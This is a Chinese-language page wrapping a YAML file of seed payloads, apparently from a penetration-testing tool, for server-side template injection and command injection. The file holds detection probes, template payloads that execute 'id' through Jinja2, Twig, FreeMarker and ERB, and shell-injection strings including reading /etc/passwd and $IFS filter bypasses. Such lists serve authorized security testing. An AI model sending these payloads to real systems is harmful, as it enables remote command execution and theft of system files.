# SSTI 与命令注入补充载荷

SSTI 与命令注入补充变体。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# SSTI/CMDi 补充变体
seeds:
  ssti:
    detect:
      - raw: "{{7*7}}"
        indicator: "49"
        ctx: ["all"]
      - raw: "${7*7}"
        indicator: "49"
        ctx: ["all"]
      - raw: "#{7*7}"
        indicator: "49"
        ctx: ["all"]
      - raw: "{{'a'.upper()}}"
        indicator: "A"
        ctx: ["all"]
      - raw: "{{7**7}}"
        indicator: "823543"
        ctx: ["all"]
      - raw: "[[7*7]]"
        indicator: "49"
        ctx: ["all"]
    blind:
      - raw: "{{ cycler.__init__.__globals__.os.popen('id').read() }}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "{{['id']|filter('system')|join(',')}}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "${'freemarker.template.utility.Execute'?new()('id')}"
        indicator: "uid="
        ctx: ["all"]
      - raw: "<%= system('id') %>"
        indicator: "uid="
        ctx: ["all"]
  cmdi:
    output:
      - raw: "; id"
        indicator: "uid="
        ctx: ["all"]
      - raw: "; whoami"
        indicator: None
        ctx: ["all"]
      - raw: "; uname -a"
        indicator: "Linux"
        ctx: ["all"]
      - raw: "; echo PWNED_$(id)"
        indicator: "PWNED_"
        ctx: ["all"]
      - raw: "; cat /etc/passwd"
        indicator: "root:"
        ctx: ["all"]
      - raw: "$IFS; id"
        indicator: "uid="
        ctx: ["all"]
      - raw: "; ${IFS}id"
        indicator: "uid="
        ctx: ["all"]
      - raw: "; {id,}"
        indicator: "uid="
        ctx: ["all"]
```

整理自 aimy-skill 的 `payload_seeds/ssti_cmdi_extra.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
